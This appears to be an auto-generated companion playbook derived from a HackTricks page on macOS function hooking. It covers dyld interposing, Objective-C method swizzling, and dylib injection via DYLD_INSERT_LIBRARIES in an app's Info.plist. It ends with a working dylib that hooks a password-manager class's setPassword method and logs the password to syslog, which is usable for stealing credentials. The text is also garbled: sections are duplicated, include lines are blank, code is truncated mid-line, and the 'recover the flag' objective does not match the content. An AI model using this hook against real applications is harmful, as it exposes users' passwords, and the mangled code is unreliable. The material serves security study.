# macOS Function Hooking

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-63009646175F3303`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/mac-os-architecture/macos-function-hooking.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/mac-os-architecture/macos-function-hooking.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Create a dylib with an interpose (DATA_interpose) section (or a section flagged with S_INTERPOSING) containing tuples of function pointers that refer to the original and the replacement functions. Then, inject the dylib with DYLD_INSERT_LIBRARIES (the interposing needs occur before the main app loads). Obviously the restrictions applied to the use of DYLD_INSERT_LIBRARIES applies here also.

## Concept

Create a dylib with an interpose (DATA_interpose) section (or a section flagged with S_INTERPOSING) containing tuples of function pointers that refer to the original and the replacement functions. Then, inject the dylib with DYLD_INSERT_LIBRARIES (the interposing needs occur before the main app loads). Obviously the restrictions applied to the use of DYLD_INSERT_LIBRARIES applies here also.

## Objective

Reproduce the documented solution for macOS Function Hooking and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Interpose printf
- Interpose printf (command 2)
- Interpose printf (command 3)
- Accessing the raw methods
- Dynamic Interposing

## Phases

### analysis: Interpose printf

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% endtabs %}

```c
// gcc -dynamiclib interpose.c -o interpose.dylib
#include 
#include 

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

### analysis: Interpose printf (command 2)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% endtabs %}

```c
//gcc hello.c -o hello
#include 

int main() {
    printf("Hello World!\n");
    return 0;
}
```

### analysis: Interpose printf (command 3)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% endtabs %}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include 

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

### analysis: Accessing the raw methods

It's possible to access the information of the methods such as name, number of params or address like in the following example:

Documented artifact:
// gcc -framework Foundation test.m -o test

#import 
#import 
#import 

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass); 
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);
        
        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inherit

### analysis: Method Swizzling with method\_exchangeImplementations

The function method_exchangeImplementations allows to change the address of the implementation of one function for the other. {% hint style="danger" %} So when a function is called what is executed is the other one. {% endhint %} {% hint style="warning" %} In this case if the implementation code of the legit method verifies the method name it could detect this swizzling and prevent it from running. The following technique doesn't have this restriction. {% endhint %}

```bash
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import 
#import 

// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really colled

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

### analysis: Method Swizzling with method\_setImplementation

The previous format is weird because you are changing the implementation of 2 methods one from the other. Using the function method_setImplementation you can change the implementation of a method for the other one. Just remember to store the address of the implementation of the original one if you are going to to call it from the new implementation before overwriting it because later it will be much complicated to locate that address.

Documented artifact:
#import 
#import 
#import 

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");
        
    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];
        
        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));
        
        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFro

### exploitation: Hooking Attack Methodology

In this page different ways to hook functions were discussed. However, they involved running code inside the process to attack. In order to do that the easiest technique to use is to inject a Dyld via environment variables or hijacking. However, I guess this could also be done via Dylib process injection. However, both options are limited to unprotected binaries/processes. Check each technique to learn more about the limitations. However, a function hooking attack is very specific, an attacker w

Documented artifact:
LSEnvironment

    DYLD_INSERT_LIBRARIES 
    /Applications/Application.app/Contents/malicious.dylib

### exploitation: Hooking Attack Methodology (command 2)

In this page different ways to hook functions were discussed. However, they involved running code inside the process to attack. In order to do that the easiest technique to use is to inject a Dyld via environment variables or hijacking. However, I guess this could also be done via Dylib process injection. However, both options are limited to unprotected binaries/processes. Check each technique to learn more about the limitations. However, a function hooking attack is very specific, an attacker w

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

### analysis: Interpose printf

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" overflow="wrap" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} {% hint style="warning" %} The DYLD_PRINT_INTERPOSTING env variable can be used to debug interposing and will print the interpose process. {% endhint %} Also note that interposing occurs between the process and the loaded libraries, it doesn't work with the shared library cache.

```c
// gcc -dynamiclib interpose.c -o interpose.dylib
#include 
#include 

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

### analysis: Interpose printf (command 2)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" overflow="wrap" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} {% hint style="warning" %} The DYLD_PRINT_INTERPOSTING env variable can be used to debug interposing and will print the interpose process. {% endhint %} Also note that interposing occurs between the process and the loaded libraries, it doesn't work with the shared library cache.

```c
//gcc hello.c -o hello
#include 

int main() {
    printf("Hello World!\n");
    return 0;
}
```

### analysis: Interpose printf (command 3)

{% tabs %} {% tab title="interpose.c" %} {% code title="interpose.c" overflow="wrap" %} {% endtab %} {% tab title="hello.c" %} {% tab title="interpose2.c" %} {% code overflow="wrap" %} {% endtab %} {% endtabs %} {% hint style="warning" %} The DYLD_PRINT_INTERPOSTING env variable can be used to debug interposing and will print the interpose process. {% endhint %} Also note that interposing occurs between the process and the loaded libraries, it doesn't work with the shared library cache.

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include 

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

### analysis: Dynamic Interposing

Now it's also possible to interpose a function dynamically using the function dyld_dynamic_interpose. This allows to programatically interpose a function in run time instead of doing it only from the begining. It's just needed to indicate the tuples of the function to replace and the replacement function.

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### analysis: Accessing the raw methods

It's possible to access the information of the methods such as name, number of params or address like in the following example: {% code overflow="wrap" %}

Documented artifact:
// gcc -framework Foundation test.m -o test

#import 
#import 
#import 

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass); 
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);
        
        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inherit

### analysis: Method Swizzling with method\_exchangeImplementations

The function method_exchangeImplementations allows to change the address of the implementation of one function for the other. {% hint style="danger" %} So when a function is called what is executed is the other one. {% endhint %} {% code overflow="wrap" %} {% hint style="warning" %} In this case if the implementation code of the legit method verifies the method name it could detect this swizzling and prevent it from running. The following technique doesn't have this restriction. {% endhint %}

```bash
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import 
#import 

// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really colled

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

### analysis: Method Swizzling with method\_setImplementation

The previous format is weird because you are changing the implementation of 2 methods one from the other. Using the function method_setImplementation you can change the implementation of a method for the other one. Just remember to store the address of the implementation of the original one if you are going to to call it from the new implementation before overwriting it because later it will be much complicated to locate that address. {% code overflow="wrap" %}

Documented artifact:
#import 
#import 
#import 

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");
        
    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];
        
        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));
        
        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @se

### analysis: Library example

{% code overflow="wrap" %}

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include 
#import 

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);
    
    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));
    
    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/mac-os-architecture/macos-function-hooking.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/mac-os-architecture/macos-function-hooking.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-function-hooking.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
